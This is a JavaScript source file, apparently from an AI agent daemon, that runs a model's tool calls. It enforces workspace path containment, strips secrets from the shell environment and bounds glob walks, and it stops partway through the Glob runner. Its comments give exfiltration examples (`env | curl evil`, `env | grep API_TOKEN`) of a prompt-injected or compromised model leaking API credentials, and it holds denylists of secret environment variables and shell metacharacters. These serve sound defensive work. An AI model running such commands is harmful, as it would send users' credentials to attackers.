/**
 * Dispatch a tool_use block from the model to the local executor that
 * implements it. Owns the result shape: returns `{ content, isError }`
 * matching what gets put inside a `tool_result` content block sent
 * back to the API on the next turn.
 *
 * All tools are gated through the caller's permission flow before this
 * runs — by the time we get here, the user has approved the call (or
 * the session is in `auto` mode which auto-approves). We don't do
 * permission gating in here; this module is execution only.
 *
 * Path safety is enforced for file tools by validateRawPathWithinCwd from
 * ws-file-ops/common.js — every file_path is resolved COMPONENT BY COMPONENT
 * (open(2)-faithfully) and confirmed to be inside the session cwd before any
 * read/write happens. Symlink escapes — including a `..` that follows a
 * symlinked component (#6923) — are blocked by walking the RAW path rather than
 * a pre-`resolve()`d one (see common.js + the 2026-04-11 production-readiness
 * audit).
 */

import { join, resolve } from 'node:path'
import { opendir, lstat, realpath, readlink } from 'node:fs/promises'
import { constants as fsConstants } from 'node:fs'
import { createLogger } from './logger.js'
import { isIP } from 'node:net'
import { lookup as dnsLookup } from 'node:dns/promises'
import { validateRawPathWithinCwd, resolveSessionCwd } from './ws-file-ops/common.js'
import { isPathWithin } from './utils/path-containment.js'
import { openNoFollow } from './ws-file-ops/open-nofollow.js'
import { executeBash, DEFAULT_BASH_TIMEOUT_MS } from './built-in-tools/bash-exec.js'
import { readFileTool, writeFileTool, editFileTool } from './built-in-tools/file-ops.js'
import {
  GLOB_PATTERN_SHELL_METACHARS,
  globPatternEscapeReason,
  globPatternEscapeMessage,
  globPatternComplexityReason,
  globPatternComplexityMessage,
  GLOB_PATTERN_MAX_BRACE_DEPTH,
  buildGrepArgs,
  buildGrepCommand,
  splitGrepNotes,
  formatWriteConfirmation,
} from './built-in-tools/tool-transforms.js'
import { TODO_STATUSES, BUILTIN_TOOL_NAMES } from './byok-tools.js'
import { CHROXY_SECRET_DENYLIST, stripInheritedChroxySecrets, stripParentClaudeSessionEnv } from './utils/spawn-env.js'
// #4186: SSRF block-list lives in its own module so the (ip, expected)
// table can grow without bloating this file's WebFetch integration tests.
// The exported helpers retain the same names as the original locals so
// the call sites below read identically.
import { isPrivateOrSpecialIp } from './ssrf-guard.js'

/**
 * Cap on Bash timeout the model can request. 10 minutes is the same
 * ceiling chroxy's Bash tool uses elsewhere — long enough for a slow
 * test suite, short enough to not strand a session if a runaway loop
 * hangs.
 */
const BASH_TIMEOUT_CEILING_MS = 600_000

/**
 * Two bounds, because they do different jobs.
 *
 * `GLOB_COLLECT_CEILING` is the memory backstop on the walk. `GLOB_MAX_MATCHES`
 * is how many paths the model is shown. Collecting more than we return is what
 * makes truncation a SORTED PREFIX rather than an arbitrary subset — and that
 * distinction was a real defect, not a nicety: with a single 10 000 cap on an
 * unsorted traversal, `Glob **\/*.ts` over a 20 000-file tree returned 10 000
 * paths, `isError: false`, no marker, and `d00`–`d09` — half the tree, the
 * alphabetically-first half — simply absent. A model would conclude those
 * directories contain no TypeScript.
 */
const GLOB_COLLECT_CEILING = 50_000
const GLOB_MAX_MATCHES = 10_000

/**
 * #7901 — a second, independent bound on the self-implemented walk, distinct
 * from `GLOB_COLLECT_CEILING` (which bounds MATCHES) and from the wall-clock
 * deadline below (the primary defense — see `walkGlob`'s doc). This bounds
 * total filesystem ENTRIES visited regardless of how many matched, closing
 * the gap where a pattern matches almost nothing across an enormous tree (the
 * exact shape #7356 measured: 200,000 files, near-zero matches) — the collect
 * ceiling never engages there, and on a fast disk the walk could visit many
 * millions of entries before the 30s deadline fires. 2,000,000 is far above
 * any tree this test suite or a real workspace plausibly has (the largest
 * fixture in this file is 15,000 files); it exists as a backstop, not the
 * primary bound.
 *
 * Read per call and overridable via `CHROXY_GLOB_MAX_ENTRIES`, the same shape
 * as `globTimeoutMs`/`CHROXY_GLOB_TIMEOUT_MS` just below — for the same
 * reason: a guard nothing can lower to a testable size is a guard nobody
 * proved fires (docs/false-safety-guards.md). An empty or unparseable value
 * falls back to the 2,000,000 default rather than disabling the bound.
 */
const GLOB_MAX_ENTRIES_VISITED_DEFAULT = 2_000_000
function globMaxEntriesVisited() {
  const raw = (process.env.CHROXY_GLOB_MAX_ENTRIES || '').trim()
  if (!/^\d+$/.test(raw)) return GLOB_MAX_ENTRIES_VISITED_DEFAULT
  const n = Number(raw)
  return n > 0 ? n : GLOB_MAX_ENTRIES_VISITED_DEFAULT
}

/**
 * Wall-clock bound on a Glob walk. Matches the 30s `executeBash` timeout the
 * shell implementation had — dropping the subprocess dropped its kill, and
 * `fs.glob` honours no AbortSignal of its own.
 *
 * Read per call, not at module load, and overridable via
 * `CHROXY_GLOB_TIMEOUT_MS`. That knob is what lets the timeout be PROVEN: a
 * test asserting a 30s bound by waiting 30s does not get written, and a test
 * that only checks the happy path is a guard whose success and whose absence
 * look identical (docs/false-safety-guards.md). A very large monorepo wanting
 * a longer budget is the secondary use.
 */
const GLOB_TIMEOUT_DEFAULT_MS = 30_000
function globTimeoutMs() {
  // Trim and require a NON-EMPTY, strictly positive integer, matching every
  // other env-timeout parser in this package (config.js, prompt-evaluator.js,
  // claude-tui-session.js). The first cut used `Number(raw) >= 0`, and
  // `Number('') === 0`: an exported-but-empty `CHROXY_GLOB_TIMEOUT_MS=` — what
  // a bare `.env` line and `docker run -e VAR` both produce — gave every Glob
  // call a 0 ms budget and disabled the tool outright, with nothing pointing at
  // the cause. The knob exists to make the timeout testable; it must not be a
  // way to switch Glob off by accident.
  const raw = (process.env.CHROXY_GLOB_TIMEOUT_MS || '').trim()
  if (!/^\d+$/.test(raw)) return GLOB_TIMEOUT_DEFAULT_MS
  const n = Number(raw)
  return n > 0 ? n : GLOB_TIMEOUT_DEFAULT_MS
}

const log = createLogger('byok-tool-executor')

/**
 * #7356 — a cap on how many Glob walks run at once, DAEMON-WIDE.
 *
 * `byok-session.js` fans every approved tool block in one model turn through
 * `Promise.all`, so one turn can start N walks, and the daemon shares a
 * 4-thread libuv pool with every Read, permission-floor lstat walk and
 * dashboard file op. Measured on #7356: 8 concurrent walks of the real
 * checkout took RSS from 126 to 691 MB. Cancelling a walk at its deadline
 * (`walkGlob`) bounds how long each one lives; this bounds how many live at
 * once. Walks past the cap queue FIFO and are NOT lost: they start the moment
 * a slot frees, and a Glob call's own deadline / abort covers its time in the
 * queue too (a queued call that times out never starts a walk at all).
 *
 * Module-level on purpose: sessions are separate objects but the libuv pool
 * and the heap are shared. Read per call and overridable via
 * `CHROXY_GLOB_MAX_CONCURRENT`, same shape as the other Glob knobs, so the
 * bound can be proven at a testable size. An empty or unparseable value falls
 * back to the default rather than lifting the bound.
 */
const GLOB_MAX_CONCURRENT_DEFAULT = 2
function globMaxConcurrent() {
  const raw = (process.env.CHROXY_GLOB_MAX_CONCURRENT || '').trim()
  if (!/^\d+$/.test(raw)) return GLOB_MAX_CONCURRENT_DEFAULT
  const n = Number(raw)
  return n > 0 ? n : GLOB_MAX_CONCURRENT_DEFAULT
}
const globWalkSlots = { active: 0, queue: [], capSince: null, lastWarnAt: null, lastLimit: Infinity }

// Test-only: awaited inside a walk right after it starts, so a test can park a
// started walk deterministically (no timing race against a real directory walk).
let globWalkStartHook = null
function __setGlobWalkStartHookForTest(fn) {
  globWalkStartHook = fn || null
}

// Test-only (#9560): runGlob races its walk against the deadline/abort, so a call
// that returns on abort leaves its walk running until the walk next sees
// `state.stop`. A test that spies on filesystem calls needs that orphan settled
// first. `null` (the production state) tracks nothing; `true` starts collecting
// every call's walk promise and `__settleGlobWalksForTest` awaits them all.
let trackedGlobWalks = null
function __setGlobWalkTrackingForTest(on) {
  trackedGlobWalks = on ? new Set() : null
}
async function __settleGlobWalksForTest() {
  while (trackedGlobWalks && trackedGlobWalks.size > 0) {
    await Promise.allSettled([...trackedGlobWalks])
  }
}

// #8349 — the limiter's clock, injectable so the stuck-at-cap check is proven
// without waiting real deadlines. null restores Date.now.
let globLimiterNow = Date.now
function __setGlobLimiterClockForTest(fn) {
  globLimiterNow = fn || Date.now
}

// Track how long the limiter has sat at its cap with no slot handed back. A
// release is progress, so it clears the clock; the pump (or a grant) that
// refills the cap restarts it.
function noteGlobCapState(limit) {
  if (globWalkSlots.active >= limit) {
    if (globWalkSlots.capSince === null) globWalkSlots.capSince = globLimiterNow()
  } else {
    globWalkSlots.capSince = null
  }
}

/**
 * #8349 — a walk stuck inside an awaited opendir/readdir (hung mount, FUSE)
 * never sees `state.stop`, so its slot is never returned and the cap turns one
 * hung call into a daemon-wide Glob outage. Log one warning when the limiter
 * has been full, with no slot released, for more than a few deadlines, and at
 * most once per that interval. Returns whether it warned. It is only evaluated
 * when a queued Glob times out, so a stuck cap with no further Glob calls is
 * silent (no timer polls it). The slot is NOT
 * force-released: the hung walk still holds a directory handle and a libuv
 * pool thread, so freeing its slot would let new walks oversubscribe exactly
 * the resource the cap protects.
 */
const GLOB_STUCK_DEADLINE_MULTIPLE = 3
function warnIfGlobWalksStuck(deadlineMs, warn = (m) => log.warn(m)) {
  const { capSince, active } = globWalkSlots
  if (capSince === null) return false
  const now = globLimiterNow()
  const threshold = GLOB_STUCK_DEADLINE_MULTIPLE * deadlineMs
  if (now - capSince <= threshold) return false
  if (globWalkSlots.lastWarnAt !== null && now - globWalkSlots.lastWarnAt <= threshold) return false
  globWalkSlots.lastWarnAt = now
  warn(`${active} Glob walks have held every walk slot for ${Math.round((now - capSince) / 1000)}s without returning; ` +
    'later Globs will time out waiting for a slot until one returns (a hung mount or blocked device?)')
  return true
}

function pumpGlobWalkSlots() {
  while (globWalkSlots.queue.length > 0 && globWalkSlots.active < globWalkSlots.queue[0].limit) {
    const waiter = globWalkSlots.queue.shift()
    globWalkSlots.active++
    waiter.resolve(makeGlobSlotRelease())
  }
  // Unconditional: a release followed by a grant that refills the cap with an
  // empty queue must restart the stuck clock too.
  noteGlobCapState(globWalkSlots.lastLimit)
}

function makeGlobSlotRelease() {
  let released = false
  return () => {
    if (released) return
    released = true
    globWalkSlots.active--
    globWalkSlots.capSince = null // a slot came back: progress, and the next stuck episode warns afresh
    globWalkSlots.lastWarnAt = null
    pumpGlobWalkSlots()
  }
}

/**
 * Take a walk slot. `granted` resolves to a `release()` function once a slot
 * is free, or to `null` if `cancel()` removed this request from the queue
 * first. `cancel()` is a no-op once the slot has been granted (the walk then
 * observes `state.stop` itself and releases in its own `finally`).
 */
function acquireGlobWalkSlot(limit) {
  globWalkSlots.lastLimit = limit
  let waiter = null
  const granted = new Promise((resolve) => {
    if (globWalkSlots.active < limit) {
      globWalkSlots.active++
      noteGlobCapState(limit)
      resolve(makeGlobSlotRelease())
      return
    }
    noteGlobCapState(limit)
    waiter = { limit, resolve }
    globWalkSlots.queue.push(waiter)
  })
  return {
    granted,
    cancel() {
      if (!waiter) return
      const i = globWalkSlots.queue.indexOf(waiter)
      if (i === -1) return
      globWalkSlots.queue.splice(i, 1)
      waiter.resolve(null)
    },
  }
}

/** Test/diagnostic view of the walk limiter: slots in use and requests queued. */
function globWalkSlotStats() {
  return { active: globWalkSlots.active, queued: globWalkSlots.queue.length }
}

/**
 * Env vars the model must NEVER see in a Bash subprocess. Centrally
 * the BYOK API key — if a malicious prompt induces the model to run
 * `env | curl evil`, the model exfiltrates the user's API credentials
 * (caught by /agent-review on PR #4060 — see #4069).
 *
 * This is the BYOK PROVIDER'S OWN credential denylist only — the model's own
 * auth material. Chroxy's daemon-private secrets (the primary API_TOKEN, the
 * ambiently-inherited CHROXY_PORT/CHROXY_HOOK_SECRET) are a SEPARATE class,
 * stripped below via the shared `CHROXY_SECRET_DENYLIST` /
 * `stripInheritedChroxySecrets()` primitives from `utils/spawn-env.js` — see
 * #8113 (found during #7360/#8111's security review: this function used to
 * strip only the two keys above, so `env | grep API_TOKEN` inside a BYOK
 * session's own Bash tool call handed a compromised/malicious model the
 * daemon's full-authority primary bearer token, plus whatever foreign
 * session's CHROXY_PORT/CHROXY_HOOK_SECRET the daemon process itself
 * happened to have ambiently inherited).
 *
 * Note: we do NOT redact every var that looks like a secret (e.g.
 * GITHUB_TOKEN, AWS_*). The user might legitimately need those in
 * their shell — they're the workspace owner. Only redact chroxy-
 * specific credentials the model has no business reading.
 */
const SECRET_ENV_DENYLIST = new Set([
  'ANTHROPIC_API_KEY',
  'CLAUDE_CODE_OAUTH_TOKEN',
])

/**
 * Build an env for the Bash/Glob/Grep subprocess that strips chroxy's
 * own secrets. Returns a plain object — pass to executeBash's `env`.
 *
 * Three layers, in order:
 *   1. `SECRET_ENV_DENYLIST` — the BYOK provider's own credential (#4069).
 *   2. `CHROXY_SECRET_DENYLIST` — daemon-private secrets that must never
 *      reach ANY spawned child, regardless of provider or mode (#6311):
 *      the full-authority primary `API_TOKEN`, and `CHROXY_INGEST_SECRET`
 *      (the `/api/events` / `/api/mailbox` bearer — see
 *      docs/security/bearer-token-authority.md §6).
 *   3. `stripInheritedChroxySecrets()` — an AMBIENTLY-inherited
 *      `CHROXY_PORT`/`CHROXY_HOOK_SECRET` (#7360's class). This BYOK Bash/Grep
 *      subprocess is not a hook-consuming child at all (BYOK sessions have no
 *      permission-hook HTTP callback — permissions are gated in-process), so
 *      there is no "this session's own value" to preserve here; any value
 *      present is necessarily a foreign session's secret.
 *
 * Exported so the strip is directly unit-testable without a real spawn.
 */
export function buildSafeBashEnv() {
  const out = {}
  for (const [k, v] of Object.entries(process.env)) {
    if (SECRET_ENV_DENYLIST.has(k)) continue
    if (CHROXY_SECRET_DENYLIST.includes(k)) continue
    out[k] = v
  }
  stripInheritedChroxySecrets(out)
  stripParentClaudeSessionEnv(out) // #8262
  return out
}

/**
 * Dispatch a single tool_use block.
 *
 * @param {object} args
 * @param {string} args.toolName       The tool name from the model
 * @param {object} args.input          The tool's input arguments (already parsed JSON)
 * @param {string} args.cwd            Session cwd — anchor for path safety
 * @param {Map} args.cwdRealCache      Per-session cache of resolved real paths
 * @param {number} args.cwdCacheTtl    Cache TTL in ms
 * @param {AbortSignal} [args.signal]  Optional abort signal — Bash exec listens
 * @param {Map}         [args.todoStore]  Per-session TodoWrite list (id → item)
 * @returns {Promise<{ content: string, isError: boolean }>}
 */
export async function executeBuiltinTool({
  toolName,
  input,
  cwd,
  cwdRealCache,
  cwdCacheTtl,
  signal,
  todoStore,
}) {
  try {
    switch (toolName) {
      case 'Read':
        return await runRead({ input, cwd, cwdRealCache, cwdCacheTtl })
      case 'Write':
        return await runWrite({ input, cwd, cwdRealCache, cwdCacheTtl })
      case 'Edit':
        return await runEdit({ input, cwd, cwdRealCache, cwdCacheTtl })
      case 'Bash':
        return await runBash({ input, cwd, signal })
      case 'Glob':
        return await runGlob({ input, cwd, cwdRealCache, cwdCacheTtl, signal })
      case 'Grep':
        return await runGrep({ input, cwd, cwdRealCache, cwdCacheTtl, signal })
      case 'WebFetch':
        return await runWebFetch({ input, signal })
      case 'TodoWrite':
        return runTodoWrite({ input, todoStore })
      default: {
        // Derive the list from BUILTIN_TOOL_NAMES so adding a tool only
        // requires updating byok-tools.js — this message can't drift.
        const known = [...BUILTIN_TOOL_NAMES].sort().join(', ')
        return {
          content: `Unknown tool: ${toolName}. The claude-byok provider ships with: ${known}. MCP and other tools land in follow-up issues.`,
          isError: true,
        }
      }
    }
  } catch (err) {
    // Anything that escapes the per-tool runner becomes an error
    // tool_result so the model can see what went wrong and possibly
    // recover. The error message is sanitized — no stack traces, just
    // the error message line.
    return {
      content: `Tool ${toolName} failed: ${err?.message || String(err)}`,
      isError: true,
    }
  }
}

/** Resolve a tool-supplied path against cwd, then validate it's inside. */
async function safeResolve(filePath, cwd, cwdRealCache, cwdCacheTtl) {
  if (typeof filePath !== 'string' || filePath.length === 0) {
    throw Object.assign(new Error('file_path is required'), { code: 'EINVAL' })
  }
  // #6923 — hand the RAW filePath (its `..` intact) to the component-wise walker.
  // Do NOT pre-`resolve(cwd, filePath)`: `resolve()` collapses a `..` that follows
  // a symlinked component LEXICALLY, so `link/../x` cancelled the symlink before it
  // was followed and an escape via a symlink-out-of-workspace + `..` looked in
  // bounds. validateRawPathWithinCwd walks the raw path open(2)-faithfully so the
  // true (escaping) destination is seen and rejected.
  const { valid, realPath, cwdReal } = await validateRawPathWithinCwd(
    filePath,
    cwd,
    cwdRealCache,
    cwdCacheTtl,
  )
  if (!valid) {
    throw Object.assign(
      new Error(`path outside workspace: ${filePath} resolves to ${realPath}, expected under ${cwdReal}`),
      { code: 'EACCES' },
    )
  }
  return realPath
}

async function runRead({ input, cwd, cwdRealCache, cwdCacheTtl }) {
  const realPath = await safeResolve(input?.file_path, cwd, cwdRealCache, cwdCacheTtl)
  const result = await readFileTool({
    filePath: realPath,
    offset: input?.offset,
    limit: input?.limit,
  })
  if (!result.ok) return { content: `${result.code}: ${result.message}`, isError: true }
  const tail = result.truncatedByLimit
    ? `\n\n[showed ${result.linesReturned} of ${result.totalLines} lines]`
    : ''
  return { content: result.content + tail, isError: false }
}

async function runWrite({ input, cwd, cwdRealCache, cwdCacheTtl }) {
  const realPath = await safeResolve(input?.file_path, cwd, cwdRealCache, cwdCacheTtl)
  const result = await writeFileTool({
    filePath: realPath,
    content: input?.content,
  })
  if (!result.ok) return { content: `${result.code}: ${result.message}`, isError: true }
  return {
    content: formatWriteConfirmation({
      bytesWritten: result.bytesWritten,
      filePath: input.file_path,
      created: result.created,
    }),
    isError: false,
  }
}

async function runEdit({ input, cwd, cwdRealCache, cwdCacheTtl }) {
  const realPath = await safeResolve(input?.file_path, cwd, cwdRealCache, cwdCacheTtl)
  const result = await editFileTool({
    filePath: realPath,
    oldString: input?.old_string,
    newString: input?.new_string,
    replaceAll: input?.replace_all === true,
  })
  if (!result.ok) return { content: `${result.code}: ${result.message}`, isError: true }
  return {
    content: `Replaced ${result.replacements} occurrence(s) in ${input.file_path}.`,
    isError: false,
  }
}

async function runBash({ input, cwd, signal }) {
  const command = input?.command
  if (typeof command !== 'string' || command.length === 0) {
    return { content: 'EINVAL: command is required', isError: true }
  }
  const requested = Number(input?.timeout)
  const timeoutMs = Number.isFinite(requested) && requested > 0
    ? Math.min(requested, BASH_TIMEOUT_CEILING_MS)
    : DEFAULT_BASH_TIMEOUT_MS

  const result = await executeBash({
    command,
    cwd,
    timeoutMs,
    signal,
    env: buildSafeBashEnv(),
  })

  // Build a single text payload — stdout, then stderr (if any), then a
  // status line. The model is the consumer here, so we err on the side
  // of being verbose about timing and exit state.
  const parts = []
  if (result.stdout) parts.push(`stdout:\n${result.stdout}`)
  if (result.stderr) parts.push(`stderr:\n${result.stderr}`)
  const statusBits = []
  if (result.timedOut) statusBits.push(`timed out after ${timeoutMs}ms`)
  if (result.aborted) statusBits.push('aborted')
  if (result.truncated) statusBits.push('output truncated at cap')
  statusBits.push(`exit=${result.exitCode ?? 'killed'}`)
  if (result.signal) statusBits.push(`signal=${result.signal}`)
  statusBits.push(`${result.durationMs}ms`)
  parts.push(`[${statusBits.join(', ')}]`)

  return {
    content: parts.join('\n\n'),
    isError: result.exitCode !== 0 || result.timedOut || result.aborted,
  }
}

// Characters in a glob pattern that allow shell-side command substitution
// or piping (GLOB_PATTERN_SHELL_METACHARS + the command builders live in the
// shared tool-transforms.js, so the host and the docker-byok container reject
// and shell out identically — #4070 / #5882).

async function runGlob({ input, cwd, cwdRealCache, cwdCacheTtl, signal }) {
  const pattern = input?.pattern
  if (typeof pattern !== 'string' || pattern.length === 0) {
    return { content: 'EINVAL: pattern is required', isError: true }
  }
  if (GLOB_PATTERN_SHELL_METACHARS.test(pattern)) {
    return {
      content: 'EINVAL: glob pattern contains shell-dangerous characters ($, `, ;, |, &, <, >, (, ), \\, newline)',
      isError: true,
    }
  }
  // #7341 — the metachar denylist above closes shell INJECTION only; it says
  // nothing about where the glob expands to. Containment is a separate rule.
  const escapeReason = globPatternEscapeReason(pattern)
  if (escapeReason) {
    return { content: globPatternEscapeMessage(escapeReason), isError: true }
  }
  // #7898 round 4 — neither check above bounds `pattern`'s length or brace
  // nesting, and every round of this PR's review has found a new way an
  // unbounded pattern makes the segment matcher (parseSegmentTokens/
  // segmentMatches, driving both compileCaseCheck's callers and walkGlob's
  // own per-entry matching below) slow or crash. See the worst-case bound
  // written above compileCaseCheck and globPatternComplexityReason's own doc
  // for the specific measured failures this closes.
  const complexityReason = globPatternComplexityReason(pattern)
  if (complexityReason) {
    return { content: globPatternComplexityMessage(complexityReason), isError: true }
  }

  // Realpath-validate the search ROOT against cwd. Pre-fix this was a
  // weak "no ..." check that let absolute paths to /etc through.
  const hasPath = typeof input?.path === 'string' && input.path.length > 0
  const validatedRoot = await safeResolveRoot(input?.path, cwd, cwdRealCache, cwdCacheTtl)
  // The walk opens exactly one canonical path. The session root is resolved
  // here; a `path` root takes its on-disk spelling (`realpath`) and is checked
  // against the workspace again. Both happen before the walk is queued, so the
  // walk never derives its own root. A path that does not exist is kept as
  // given, so it behaves as before (no matches).
  let realRoot
  if (!hasPath) {
    realRoot = await resolveSessionCwd(cwd, cwdRealCache, cwdCacheTtl)
  } else {
    try {
      realRoot = await realpath(validatedRoot)
    } catch (err) {
      if (err?.code !== 'ENOENT') throw err
      realRoot = validatedRoot
    }
    const cwdReal = await resolveSessionCwd(cwd, cwdRealCache, cwdCacheTtl)
    if (!isPathWithin(realRoot, cwdReal)) {
      return { content: `EACCES: path outside workspace: ${input.path} resolves to ${realRoot}, expected under ${cwdReal}`, isError: true }
    }
  }
  // The search root is resolved once per walk: checks made during the walk
  // resolve it from this map rather than from the shared, time-limited cache.
  const walkCache = new Map([[resolve(realRoot), { resolved: realRoot, ts: Date.now() }]])
  const walkCacheTtl = Infinity

  // #7918 — a brace alternative spanning a '/' (`{dup,nested/dup}`) has no
  // representation in the per-segment compiled matcher below, which splits
  // the pattern on '/' before parsing braces at all — see `expandBraces`'s
  // doc for the full history. `hasSlashSpanningBrace` is a cheap gate: the
  // ordinary, far more common non-spanning brace (`*.{ts,js}`) keeps the
  // existing single-compile, single-walk path completely unchanged below
  // (`patterns.length === 1`, `patterns[0] === pattern`); only a
  // genuinely-spanning pattern pays for the multi-pattern expand-and-union
  // path. #7951 — a `{X..Y}` range (`file{1..3}.txt`) has the SAME gap: it
  // has no representation in the per-segment compiler either (which never
  // expands `..`), and very often does not span a '/' at all, so
  // `hasRangeBrace` is a second, independent gate alongside the first.
  let patterns
  if (hasSlashSpanningBrace(pattern) || hasRangeBrace(pattern)) {
    const expanded = expandBraces(pattern)
    if (expanded === null) {
      return {
        content: globPatternComplexityMessage(`more than ${GLOB_BRACE_EXPANSION_CAP} brace alternatives`),
        isError: true,
      }
    }
    // #7918 review — an alternative that expands to an ABSOLUTE path is
    // dropped, not walked. `globPatternEscapeReason` refuses a pattern that
    // STARTS with `/` or has one right after `{`/`,`, but concatenation can
    // still produce one: `{,x}/etc/{p,q/r}` passes that check and expands to
    // `/etc/p`. `compileCaseCheck` drops the empty leading segment, so
    // walking it would search `etc/p` under the WORKSPACE — never an escape
    // (the walk is rooted at `realRoot`), but a match `fs.glob` never makes:
    // it looks for the real `/etc/p`, which confinement then withholds. A
    // dropped alternative contributes nothing, which is exactly `fs.glob`'s
    // confined answer for it. Duplicates are dropped too: two alternatives
    // that expand to the same string would only walk the tree twice.
    patterns = [...new Set(expanded.filter((p) => !p.startsWith('/')))]
  } else {
    patterns = [pattern]
  }
  // #7951 review — `globPatternComplexityReason`'s depth half counts every
  // `{`/`}`, which bounds a BRACKET-OBLIVIOUS parser (bash in the container).
  // This host's parser pairs braces bracket-AWARE, so a `}` inside `[...]`
  // walks that counter down while the parser keeps nesting: `{,` x30 + `[` +
  // `}` x30 + `]`, repeated, reached 480 real `alt` levels in 1,953
  // characters with the counter never above 30, and overflowed the stack
  // inside the matcher with less headroom (`--stack-size=250`). Same ceiling,
  // measured the way THIS parser pairs, on exactly the strings the walk will
  // compile. The raw pattern's reading is NOT enough: an alternative split out
  // of a bracket expression puts the braces that expression hid into plain
  // text — `{[,` + `{`x30 + `]}` reads one level raw, and its second
  // alternative opens 30 — so 9 such groups read 1 level raw and expand to a
  // 270-level `alt` nest (pinned in byok-tool-executor.test.js, "applied to
  // every EXPANSION"). Linear in the expansion's total length; see
  // `hostBraceNestingDepth`'s COST note for the measured bound.
  if (patterns.some(hostBraceDepthExceeded)) {
    return {
      content: globPatternComplexityMessage(`"{" nesting deeper than ${GLOB_PATTERN_MAX_BRACE_DEPTH} levels`),
      isError: true,
    }
  }

  // #7341 — if the pattern NAMES a directory outright and that directory
  // resolves outside the workspace, say so instead of returning "No matches".
  //
  // Containment itself is unchanged: every match is still confined below, and
  // a symlink the caller merely DISCOVERED through a wildcard is still withheld
  // in silence, because naming it would be the existence oracle that silence
  // exists to prevent. This is the other case. When the caller writes
  // `node_modules/**` and `node_modules` is a symlink into a pnpm store, a
  // shared `.venv`, or a sibling repo, "No matches" is a baffling answer to a
  // question the caller already knew the shape of — and it leaks nothing,
  // because passing the very same path as `input.path` ALREADY returns exactly
  // this error. It also makes `pattern` and `path` consistent rather than
  // mysteriously different for the same directory.
  //
  // #7918 — scoped to a call that walks exactly ONE pattern (the unexpanded
  // one, or the sole distinct result of an expansion): a brace-expanded
  // multi-pattern call silently discovers-and-withholds an out-of-bounds
  // alternative the same way a wildcard-reached symlink already does
  // elsewhere in this function, rather than early-erroring on whichever
  // alternative happens to resolve outside the workspace first.
  if (patterns.length === 1) {
    const literalPrefix = literalDirPrefix(patterns[0])
    if (literalPrefix) {
      await safeResolveRoot(literalPrefix, realRoot, walkCache, walkCacheTtl)
    }
  }

  // Check the signal BEFORE the walk: the in-loop check is only reached when
  // the walk yields, so an already-aborted call on a pattern that matches
  // nothing used to run the whole tree and then report a cheerful "No matches".
  // The container Glob has always had this pre-check; the host lacked it, which
  // made the two backends answer differently for identical input.
  if (signal?.aborted) return { content: 'Glob interrupted', isError: true }

  // #7901 — the host no longer calls `fs.glob` (`node:fs/promises`'s `glob()`)
  // at all. Its own segment matcher backtracks catastrophically on the exact
  // pattern shapes `compileCaseCheck`'s DP was rewritten to handle safely
  // (#7898) — measured 87 SECONDS for `*a*a*a*a*a*a*a*a*a*a*b.ts` against one
  // 40-character near-miss real name, synchronously, no chroxy code involved,
  // which froze the WHOLE DAEMON's event loop (every session, every WS
  // client, the tunnel health checks) for the duration and which the 30s
  // walk-timeout race below cannot interrupt (the timer cannot fire while the
  // event loop it depends on is the thing blocked). `fs.glob` also honours no
  // AbortSignal (#7356 — an aborted or timed-out call left the walk running,
  // unbounded, after the tool result was already sent) and hard-codes
  // case-INSENSITIVE candidate generation on macOS/Windows with a
  // candidate-generation bug for negated bracket classes (#7899) that a
  // post-hoc case re-check over its candidates could never recover, because
  // the candidate fs.glob needed to produce in the first place was never
  // generated.
  //
  // `walkGlob` below replaces it with a self-implemented `fs.promises.opendir`
  // walk: at each real directory, it tracks which pattern-segment positions
  // ("matchers", from `compileCaseCheck` — the SAME non-backtracking DP #7898
  // added) are still reachable, and tests every real directory entry against
  // them via `segmentMatches` — case-sensitively BY CONSTRUCTION, since it
  // compares pattern text to the REAL on-disk name at the moment `opendir`
  // reads it, never a candidate `fs.glob` echoed back. Confinement
  // (`validateRawPathWithinCwd`, #6923's shared componentwise resolver) is
  // checked before the walk either descends into, or reports a match for, any
  // symlinked entry — so an out-of-bounds symlinked directory is never even
  // opened, which is strictly stronger than the old post-hoc filter that
  // enumerated it via `fs.glob` first and discarded the result afterward. The
  // deadline/abort race below checks in with the walk at every directory
  // entry (an `opendir` read is a real, yielding async operation), so the
  // event loop keeps turning throughout, and stopping the walk is a matter of
  // setting a flag the walk's own loop observes on its very next iteration —
  // not, as with `fs.glob`, hoping a signal it ignores gets noticed.
  // #7910 review round 2 (parity) — a pattern ending in `/` (any number of
  // trailing slashes; `compileCaseCheck` already drops the empty segment(s)
  // they produce, so the compiled `matchers` are identical either way) means
  // DIRECTORIES ONLY, matching `fs.glob`'s own observed behavior exactly:
  // verified directly, `sub/*/` matches a real subdirectory but not a plain
  // file NOR a symlink pointing at a directory (`sub/dirlink -> inner` is
  // excluded from `sub/*/`'s results) — so this is `dirent.isDirectory()`
  // specifically, never "dir-like". #7918 — computed per EXPANDED pattern
  // (`patterns`, `[pattern]` in the un-expanded common case), since a
  // brace alternative can itself end in `/` independently of its siblings
  // (`{a/,b}` — one directory-only, the other not).
  const files = []
  // ONE timer sets the flag and releases the race, so the two cannot resolve
  // in either order — a second, independent timer would let the race finish
  // before `state.stop` was assigned and report success on a timed-out walk.
  // The abort listener shares that single release for the same reason.
  const state = { stop: null, visited: 0 }
  let releaseDeadline
  const deadlineReached = new Promise((resolve) => { releaseDeadline = resolve })
  const timeoutMs = globTimeoutMs()
  const maxEntries = globMaxEntriesVisited()
  const deadline = setTimeout(() => { state.stop = 'timed out'; releaseDeadline() }, timeoutMs)
  deadline.unref?.()
  const onAbort = () => { state.stop = 'interrupted'; releaseDeadline() }
  signal?.addEventListener?.('abort', onAbort, { once: true })
  // #7918 — one walk per expanded pattern, SHARING `state`/`files`/`maxEntries`
  // across all of them: the deadline/abort/entries-visited budgets are for
  // the WHOLE Glob call, not reset per alternative (a brace pattern with N
  // alternatives must not get N times the time or entry budget). Each walk
  // still checks `state.stop`/the collect ceiling before starting, so a
  // deadline or abort hit partway through stops the REMAINING alternatives
  // too, not just the one in flight.
  // #7356 — take a walk slot before walking (see `globMaxConcurrent`). The
  // deadline timer above is already running, so time spent queued counts
  // against this call's budget; a call that times out or is aborted while
  // still queued is dequeued below and never starts a walk.
  const slot = acquireGlobWalkSlot(globMaxConcurrent())
  // #8349 — whether this call's walk ever got a slot. A timeout with no slot
  // was spent queued behind other walks, which is not the same as a slow walk.
  let walkStarted = false
  async function collectAll() {
    const release = await slot.granted
    if (release === null) return
    // Known, unreachable-in-practice edge: a slot granted after the deadline
    // already fired is not "started" (the loop below returns at once and the
    // late grant releases in `finally`), so such a call keeps the queued message.
